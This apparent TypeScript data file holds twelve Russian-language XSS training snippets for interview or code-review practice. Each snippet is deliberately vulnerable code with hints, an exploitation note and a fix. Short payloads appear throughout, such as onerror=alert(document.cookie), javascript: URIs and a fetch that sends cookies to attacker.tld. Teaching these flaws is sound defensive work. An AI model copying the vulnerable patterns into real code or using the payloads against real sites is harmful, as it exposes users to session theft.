import type { Snippet } from '../types/domain'

export const XSS_SNIPPETS: Snippet[] = [
  {
    id: 'go-xss-template-html-01',
    title: 'Go (html/template): Отключение автоэкранирования через приведение к template.HTML',
    language: 'go',
    category: 'xss',
    difficulty: 'junior',
    tags: ['go', 'html/template', 'template.HTML'],
    isVulnerable: true,
    vulnerableLines: [10, 24],
    code: `package handlers

import (
	"html/template"
	"net/http"
)

type ReviewView struct {
	Author string
	Body   template.HTML
}

var reviewTpl = template.Must(template.New("review").Parse(\`
<div class="review">
  <strong>{{.Author}}</strong>
  <div class="review-body">{{.Body}}</div>
</div>
\`))

func RenderReviewHandler(w http.ResponseWriter, r *http.Request) {
	rawComment := r.FormValue("comment")
	view := ReviewView{
		Author: r.FormValue("author"),
		Body:   template.HTML(rawComment),
	}

	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	reviewTpl.Execute(w, view)
}`,
    hints: [
      'Хотя используется пакет html/template, посмотрите на типы полей в структуре ReviewView.',
      'Поле Body имеет тип template.HTML.',
      'Приведение template.HTML(rawComment) полностью отключает экранирование для Body.',
    ],
    explanation: {
      rootCause:
        'Тип template.HTML сообщает движку html/template, что строка уже доверена и безопасна. Преобразование пользовательского rawComment в template.HTML отключает автоэкранирование.',
      exploitation:
        'Передача в comment <img src=x onerror=alert(document.cookie)> исполняет произвольный JavaScript в браузере.',
      fixCode: `type ReviewView struct {
	Author string
	Body   string // или предварительная очистка через bluemonday.UGCPolicy().Sanitize(rawComment)
}`,
      fixNotes:
        'Используйте обычный string, а если нужен форматированный HTML — очищайте его на сервере через bluemonday перед приведением к template.HTML.',
      interviewChecklist: [
        'Понимать назначение template.HTML в Go html/template',
        'Предложить string (для текста) или bluemonday (для безопасного HTML)',
      ],
    },
  },
  {
    id: 'go-xss-template-url-02',
    title: 'Go (html/template): Обход фильтрации схем в атрибуте href через template.URL',
    language: 'go',
    category: 'xss',
    difficulty: 'middle',
    tags: ['go', 'html/template', 'template.URL'],
    isVulnerable: true,
    vulnerableLines: [10, 23],
    code: `package handlers

import (
	"html/template"
	"net/http"
)

type SellerProfile struct {
	Name       string
	WebsiteURL template.URL
}

var profileTpl = template.Must(template.New("profile").Parse(\`
<div class="seller-card">
  <h2>{{.Name}}</h2>
  <a href="{{.WebsiteURL}}" rel="nofollow noopener">Перейти на сайт продавца</a>
</div>
\`))

func SellerCardHandler(w http.ResponseWriter, r *http.Request) {
	site := r.URL.Query().Get("site")
	data := SellerProfile{
		Name:       "Магазин электроники",
		WebsiteURL: template.URL(site),
	}

	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	profileTpl.Execute(w, data)
}`,
    hints: [
      'По умолчанию html/template защищает href="..." (заменяя javascript: на #ZgotmplZ).',
      'Почему здесь эта защита не сработает?',
      'Приведение template.URL(site) отключает проверку схемы протокола в html/template.',
    ],
    explanation: {
      rootCause:
        'Преобразование пользовательской строки в template.URL отключает встроенную в html/template проверку опасных схем (javascript:, data:) в атрибуте href.',
      exploitation:
        'Запрос ?site=javascript:alert(document.cookie) вставляет псевдопротокол в href и выполняет JS при клике по ссылке.',
      fixCode: `// Хранить WebsiteURL как string (html/template сам заблокирует javascript:)
// + явно проверять схему через url.Parse:
u, err := url.Parse(site)
if err != nil || (u.Scheme != "http" && u.Scheme != "https") {
	// reject
}`,
      fixNotes:
        'Оставьте поле типом string и явно проверяйте схему через url.Parse (разрешая только http и https).',
      interviewChecklist: [
        'Знать, что html/template защищает href для string, но отключает защиту для template.URL',
        'Валидировать схему (http/https) через url.Parse',
      ],
    },
  },
  {
    id: 'go-xss-text-template-03',
    title: 'Go (text/template): Использование текстового шаблонизатора для генерации HTML',
    language: 'go',
    category: 'xss',
    difficulty: 'junior',
    tags: ['go', 'text/template'],
    isVulnerable: true,
    vulnerableLines: [5, 23],
    code: `package notifications

import (
	"bytes"
	"text/template"
)

type OrderReceiptEmail struct {
	BuyerName string
	ItemTitle string
}

const emailHTML = \`
<html>
  <body>
    <p>Здравствуйте, {{.BuyerName}}!</p>
    <p>Вы оформили заказ на товар: <b>{{.ItemTitle}}</b></p>
  </body>
</html>
\`

func BuildReceiptHTML(data OrderReceiptEmail) (string, error) {
	tpl, err := template.New("receipt").Parse(emailHTML)
	if err != nil {
		return "", err
	}

	var buf bytes.Buffer
	if err := tpl.Execute(&buf, data); err != nil {
		return "", err
	}
	return buf.String(), nil
}`,
    hints: [
      'Синтаксис шаблона выглядит стандартно. Обратите внимание на секцию import.',
      'Импортирован пакет "text/template" вместо "html/template".',
      'text/template не выполняет HTML-экранирование подставляемых значений.',
    ],
    explanation: {
      rootCause:
        'Пакет text/template имеет одинаковый API с html/template, но не знает о структуре HTML и вообще не экранирует подставляемые строки.',
      exploitation:
        'HTML-теги в BuyerName или ItemTitle попадают в письмо/HTML-страницу в исходном виде (HTML Injection / XSS при открытии в веб-интерфейсе).',
      fixCode: `import (
	"bytes"
	"html/template"
)`,
      fixNotes:
        'Для генерации любой HTML-разметки (страниц, писем, PDF из HTML) импортируйте исключительно html/template.',
      interviewChecklist: [
        'Заметить импорт text/template вместо html/template',
        'Заменить импорт на html/template',
      ],
    },
  },
  {
    id: 'php-xss-blade-unescaped-04',
    title: 'PHP (Laravel Blade): Неэкранированный вывод через {!! !!} (Stored XSS)',
    language: 'php',
    category: 'xss',
    difficulty: 'junior',
    tags: ['php', 'laravel', 'blade', 'stored-xss'],
    isVulnerable: true,
    vulnerableLines: [7],
    code: `{{-- resources/views/adverts/show.blade.php --}}
<article class="advert-details">
    <h1>{{ $advert->title }}</h1>
    <div class="advert-price">{{ $advert->price }} руб.</div>

    <section class="advert-description">
        {!! $advert->description !!}
    </section>
</article>`,
    hints: [
      'Сравните синтаксис вывода заголовка/цены и описания объявления.',
      'В Blade конструкция {!! ... !!} отключает экранирование htmlspecialchars.',
      'Сохранённый в описании тег <script> или <img onerror=...> выполнится у всех посетителей.',
    ],
    explanation: {
      rootCause:
        'Синтаксис {!! $advert->description !!} в Blade выводит строку без HTML-экранирования (в отличие от {{ ... }}).',
      exploitation:
        'Продавец сохраняет в описании объявления <img src=x onerror="fetch(...)">, и код выполняется у каждого покупателя (Stored XSS).',
      fixCode: `<section class="advert-description">
    {!! nl2br(e($advert->description)) !!}
</section>
{{-- или чистый {{ $advert->description }}, либо HTML Purifier для rich-text --}}`,
      fixNotes:
        'Используйте {{ $advert->description }} (или nl2br(e(...))), а если нужен rich-text — предварительно очищайте HTML через HTML Purifier.',
      interviewChecklist: [
        'Указать на небезопасный вывод {!! !!} в Blade',
        'Предложить {{ ... }} или HTML Purifier для форматированного текста',
      ],
    },
  },
  {
    id: 'php-xss-blade-href-05',
    title: 'PHP (Laravel Blade): Вставка пользовательского URL в href="{{ $url }}" без проверки схемы',
    language: 'php',
    category: 'xss',
    difficulty: 'junior',
    tags: ['php', 'laravel', 'blade', 'href'],
    isVulnerable: true,
    vulnerableLines: [6],
    code: `{{-- resources/views/sellers/contacts.blade.php --}}
<div class="seller-contacts">
    <span class="seller-name">{{ $seller->display_name }}</span>

    @if($seller->portfolio_url)
        <a href="{{ $seller->portfolio_url }}" target="_blank" rel="noopener noreferrer">
            Портфолио продавца
        </a>
    @endif
</div>`,
    hints: [
      'Здесь используется безопасный вывод {{ $seller->portfolio_url }}. Разве это не защищает от XSS?',
      '{{ }} экранирует <, >, " и &, но не проверяет схему URL внутри атрибута href.',
      'Ссылка javascript:alert(document.cookie) пройдёт htmlspecialchars и сработает при клике.',
    ],
    explanation: {
      rootCause:
        'Экранирование {{ }} в Blade не препятствует использованию псевдопротоколов javascript: или data: внутри атрибута href.',
      exploitation:
        'Продавец сохраняет в профиле ссылку javascript:fetch(\'https://attacker.tld/?c=\'+document.cookie), которая выполняется при клике.',
      fixCode: `// Валидация при сохранении и/или перед рендером:
$scheme = parse_url($seller->portfolio_url, PHP_URL_SCHEME);
if (!in_array(strtolower((string) $scheme), ['http', 'https'], true)) {
    // не рендерить или отклонить
}`,
      fixNotes:
        'Проверяйте схему URL через parse_url($url, PHP_URL_SCHEME) на соответствие белому списку ["http", "https"].',
      interviewChecklist: [
        'Объяснить, почему htmlspecialchars / {{ }} не защищает href от javascript:',
        'Добавить whitelist схем http/https через parse_url',
      ],
    },
  },
  {
    id: 'php-xss-htmlspecialchars-noquotes-06',
    title: 'PHP: Вызов htmlspecialchars() с флагом ENT_NOQUOTES внутри одинарных кавычек',
    language: 'php',
    category: 'xss',
    difficulty: 'middle',
    tags: ['php', 'htmlspecialchars', 'ent_noquotes'],
    isVulnerable: true,
    vulnerableLines: [6, 12],
    code: `<?php

declare(strict_types=1);

$searchQuery = (string) ($_GET['q'] ?? '');
$escapedQuery = htmlspecialchars($searchQuery, ENT_NOQUOTES, 'UTF-8');
?>
<!doctype html>
<html lang="ru">
<body>
  <form action="/search" method="get">
    <input type='text' name='q' value='<?= $escapedQuery ?>'>
    <button type='submit'>Найти</button>
  </form>
</body>
</html>`,
    hints: [
      'Посмотрите на второй аргумент htmlspecialchars() и на кавычки в атрибуте value=...',
      'Флаг ENT_NOQUOTES оставляет одинарные и двойные кавычки неэкранированными.',
      'Через ?q=\' autofocus onfocus=\'alert(1) можно выйти из value=\'...\'.',
    ],
    explanation: {
      rootCause:
        'Флаг ENT_NOQUOTES не экранирует ни двойные, ни одинарные кавычки (аналогично ENT_COMPAT в PHP < 8.1 для одинарных кавычек), а атрибут value заключён в одинарные кавычки.',
      exploitation:
        'Параметр ?q=\' autofocus onfocus=\'alert(1) выходит за пределы value и внедряет обработчик событий (Reflected XSS).',
      fixCode: `$escapedQuery = htmlspecialchars($searchQuery, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8');
// и в шаблоне: value="<?= $escapedQuery ?>"`,
      fixNotes:
        'Всегда используйте ENT_QUOTES | ENT_SUBSTITUTE и заключайте HTML-атрибуты в двойные кавычки.',
      interviewChecklist: [
        'Заметить ENT_NOQUOTES + одинарные кавычки атрибута',
        'Показать выход из атрибута через \' autofocus onfocus=...',
        'Использовать ENT_QUOTES | ENT_SUBSTITUTE',
      ],
    },
  },
  {
    id: 'ts-xss-react-dangerously-07',
    title: 'TypeScript (React): Рендеринг пользовательского HTML через dangerouslySetInnerHTML',
    language: 'javascript',
    category: 'xss',
    difficulty: 'junior',
    tags: ['typescript', 'react', 'dangerouslySetInnerHTML'],
    isVulnerable: true,
    vulnerableLines: [17],
    code: `import React from 'react';

interface SupportMessageProps {
  senderName: string;
  htmlBody: string;
}

export const SupportMessageItem: React.FC<SupportMessageProps> = ({
  senderName,
  htmlBody,
}) => {
  return (
    <div className="message-card">
      <div className="message-author">{senderName}</div>
      <div
        className="message-content"
        dangerouslySetInnerHTML={{ __html: htmlBody }}
      />
    </div>
  );
};`,
    hints: [
      '{senderName} в JSX экранируется автоматически. А что с htmlBody?',
      'dangerouslySetInnerHTML передаёт строку напрямую в innerHTML.',
      'Перед передачей в __html строку нужно очищать через DOMPurify.sanitize(htmlBody).',
    ],
    explanation: {
      rootCause:
        'dangerouslySetInnerHTML передаёт htmlBody напрямую в innerHTML без экранирования и санитизации.',
      exploitation:
        'Передача <img src=x onerror=alert(1)> в htmlBody приводит к выполнению JS в контексте сессии пользователя.',
      fixCode: `import DOMPurify from 'dompurify';
// ...
dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(htmlBody) }}`,
      fixNotes:
        'Откажитесь от dangerouslySetInnerHTML в пользу обычного текста/Markdown-рендера, либо очищайте HTML через DOMPurify.sanitize() с ограниченным списком тегов и атрибутов.',
      interviewChecklist: [
        'Найти dangerouslySetInnerHTML={{ __html: htmlBody }}',
        'Предложить DOMPurify.sanitize() (или отказ от сырого HTML)',
      ],
    },
  },
  {
    id: 'ts-xss-react-href-08',
    title: 'TypeScript (React): Небезопасная подстановка внешней ссылки в атрибут href',
    language: 'javascript',
    category: 'xss',
    difficulty: 'junior',
    tags: ['typescript', 'react', 'href'],
    isVulnerable: true,
    vulnerableLines: [15],
    code: `import React from 'react';

interface StoreHeaderProps {
  storeTitle: string;
  externalWebsite: string;
}

export const StoreHeader: React.FC<StoreHeaderProps> = ({
  storeTitle,
  externalWebsite,
}) => {
  return (
    <header className="store-header">
      <h1>{storeTitle}</h1>
      <a href={externalWebsite} target="_blank" rel="noopener noreferrer">
        Официальный сайт
      </a>
    </header>
  );
};`,
    hints: [
      'Защищает ли React от javascript: в пропе href={externalWebsite}?',
      'React только пишет warning в консоль в dev-режиме, но не блокирует javascript: URL.',
      'Проверяйте URL через new URL(...) и разрешайте только http: / https:.',
    ],
    explanation: {
      rootCause:
        'React не блокирует схемы javascript: и data: в пропе href, поэтому пользовательский externalWebsite может содержать исполняемый URI.',
      exploitation:
        'Атакующий сохраняет externalWebsite = "javascript:alert(document.domain)", и при клике на ссылку в браузере жертвы выполняется JS.',
      fixCode: `function getSafeHttpUrl(raw: string): string {
  try {
    const u = new URL(raw);
    return u.protocol === 'http:' || u.protocol === 'https:' ? u.toString() : '#';
  } catch {
    return '#';
  }
}`,
      fixNotes:
        'Разбирайте externalWebsite через new URL() и проверяйте parsed.protocol === "http:" || parsed.protocol === "https:".',
      interviewChecklist: [
        'Знать, что React не блокирует javascript: в <a href={...}>',
        'Добавить валидацию протокола через new URL()',
      ],
    },
  },
  {
    id: 'ts-xss-vue-vhtml-09',
    title: 'TypeScript (Vue 3): Вывод недоверенного контента через директиву v-html',
    language: 'javascript',
    category: 'xss',
    difficulty: 'junior',
    tags: ['typescript', 'vue', 'v-html'],
    isVulnerable: true,
    vulnerableLines: [15],
    code: `<script setup lang="ts">
interface ProductArticle {
  title: string;
  formattedSummary: string;
}

defineProps<{
  article: ProductArticle;
}>();
</script>

<template>
  <section class="product-overview">
    <h2>{{ article.title }}</h2>
    <div class="summary" v-html="article.formattedSummary"></div>
  </section>
</template>`,
    hints: [
      'Интерполяция {{ article.title }} безопасна, а что делает директива v-html?',
      'v-html вставляет строку как сырой HTML, отключая защиту Vue от XSS.',
      'Замените v-html на {{ ... }} или очищайте строку через DOMPurify.sanitize() в computed.',
    ],
    explanation: {
      rootCause:
        'Директива v-html интерпретирует содержимое formattedSummary как сырой HTML и отключает автоэкранирование Vue.',
      exploitation:
        'Внедрение <img src=x onerror=...> в formattedSummary приводит к исполнению скрипта при просмотре карточки товара.',
      fixCode: `const safeSummary = computed(() => DOMPurify.sanitize(props.article.formattedSummary));
// в шаблоне: <div class="summary" v-html="safeSummary"></div> (или {{ article.formattedSummary }})`,
      fixNotes:
        'Замените v-html на текстовую интерполяцию {{ }} либо пропускайте значение через DOMPurify.sanitize() в computed-свойстве.',
      interviewChecklist: [
        'Найти директиву v-html="article.formattedSummary"',
        'Предложить {{ }} или DOMPurify.sanitize()',
      ],
    },
  },
  {
    id: 'ts-xss-dom-innerhtml-10',
    title: 'TypeScript (Browser DOM): DOM-based XSS при вставке параметров URL в innerHTML',
    language: 'javascript',
    category: 'xss',
    difficulty: 'junior',
    tags: ['typescript', 'dom-xss', 'innerHTML'],
    isVulnerable: true,
    vulnerableLines: [10],
    code: `export function renderSearchStatusBanner(): void {
  const params = new URLSearchParams(window.location.search);
  const query = params.get('q');
  const container = document.getElementById('search-status');

  if (!query || !container) {
    return;
  }

  container.innerHTML = \`Показаны результаты по запросу: <strong>\${query}</strong>\`;
}`,
    hints: [
      'Здесь нет сервера — всё происходит в браузере (Source: location.search, Sink: innerHTML).',
      'Строка query из URL конкатенируется в HTML без экранирования.',
      'Используйте document.createElement("strong") и textContent вместо innerHTML.',
    ],
    explanation: {
      rootCause:
        'Недоверенный параметр q из window.location.search (Source) без кодирования вставляется в container.innerHTML (Sink) — классический DOM-based XSS.',
      exploitation:
        'Переход по ссылке ?q=<img+src=x+onerror=alert(1)> исполняет JS на клиенте (часто минуя серверные WAF).',
      fixCode: `container.textContent = 'Показаны результаты по запросу: ';
const strong = document.createElement('strong');
strong.textContent = query;
container.appendChild(strong);`,
      fixNotes:
        'Для безопасного обновления DOM создавайте элементы через document.createElement и задавайте текст через textContent.',
      interviewChecklist: [
        'Определить Source (URLSearchParams) и Sink (innerHTML) для DOM-based XSS',
        'Заменить innerHTML на createElement + textContent',
      ],
    },
  },
  {
    id: 'ts-xss-dom-location-assign-11',
    title: 'TypeScript (Browser DOM): DOM-based XSS через небезопасный редирект window.location.assign()',
    language: 'javascript',
    category: 'xss',
    difficulty: 'middle',
    tags: ['typescript', 'dom-xss', 'location-assign'],
    isVulnerable: true,
    vulnerableLines: [10],
    code: `export function handlePostAuthRedirect(): void {
  const params = new URLSearchParams(window.location.search);
  const nextUrl = params.get('next');

  if (!nextUrl) {
    window.location.assign('/profile');
    return;
  }

  window.location.assign(nextUrl);
}`,
    hints: [
      'Что произойдёт, если в ?next= передать не https://..., а javascript:alert(1)?',
      'window.location.assign() с javascript:-URI выполняет JavaScript прямо в текущем контексте страницы!',
      'Проверяйте, что new URL(nextUrl, window.location.origin).origin === window.location.origin.',
    ],
    explanation: {
      rootCause:
        'Передача контролируемого параметра next в window.location.assign() открывает одновременно Open Redirect и DOM-based XSS (через javascript: URI).',
      exploitation:
        'Ссылка ?next=javascript:alert(document.cookie) приводит к выполнению JavaScript после авторизации.',
      fixCode: `const parsed = new URL(nextUrl, window.location.origin);
if (parsed.origin !== window.location.origin) {
  window.location.assign('/profile');
  return;
}
window.location.assign(parsed.pathname + parsed.search + parsed.hash);`,
      fixNotes:
        'Проверяйте через new URL(nextUrl, window.location.origin), что origin совпадает с текущим доменом (это автоматически отсекает и внешние домены, и схему javascript:).',
      interviewChecklist: [
        'Увидеть не только Open Redirect, но и DOM XSS через javascript: в location.assign',
        'Валидировать origin через new URL(nextUrl, window.location.origin)',
      ],
    },
  },
  {
    id: 'java-xss-thymeleaf-utext-12',
    title: 'Java (Spring Boot + Thymeleaf): Отключение экранирования через th:utext',
    language: 'java',
    category: 'xss',
    difficulty: 'junior',
    tags: ['java', 'spring-boot', 'thymeleaf', 'stored-xss'],
    isVulnerable: true,
    vulnerableLines: [6],
    code: `<!DOCTYPE html>
<html xmlns:th="http://www.thymeleaf.org" lang="ru">
<body>
  <div class="seller-bio-block">
    <h3 th:text="\${seller.name}">Имя продавца</h3>
    <div class="bio-text" th:utext="\${seller.bio}">Описание профиля</div>
  </div>
</body>
</html>`,
    hints: [
      'Сравните атрибуты th:text и th:utext в шаблоне Thymeleaf.',
      'th:utext (unescaped text) отключает HTML-экранирование.',
      'Используйте th:text или очищайте seller.bio через OWASP Java HTML Sanitizer.',
    ],
    explanation: {
      rootCause:
        'Атрибут th:utext в Thymeleaf вставляет значение ${seller.bio} в DOM без экранирования, что создаёт Stored XSS.',
      exploitation:
        'Продавец сохраняет в bio тег <script> или <img src=x onerror=...>, который выполняется у всех посетителей профиля.',
      fixCode: `<div class="bio-text" th:text="\${seller.bio}">Описание профиля</div>`,
      fixNotes:
        'Используйте th:text для пользовательских данных; при необходимости HTML-форматирования предварительно очищайте строку на бэкенде с помощью OWASP Java HTML Sanitizer.',
      interviewChecklist: [
        'Указать на th:utext как источник Stored XSS',
        'Заменить на th:text (или добавить OWASP Java HTML Sanitizer)',
      ],
    },
  },
]
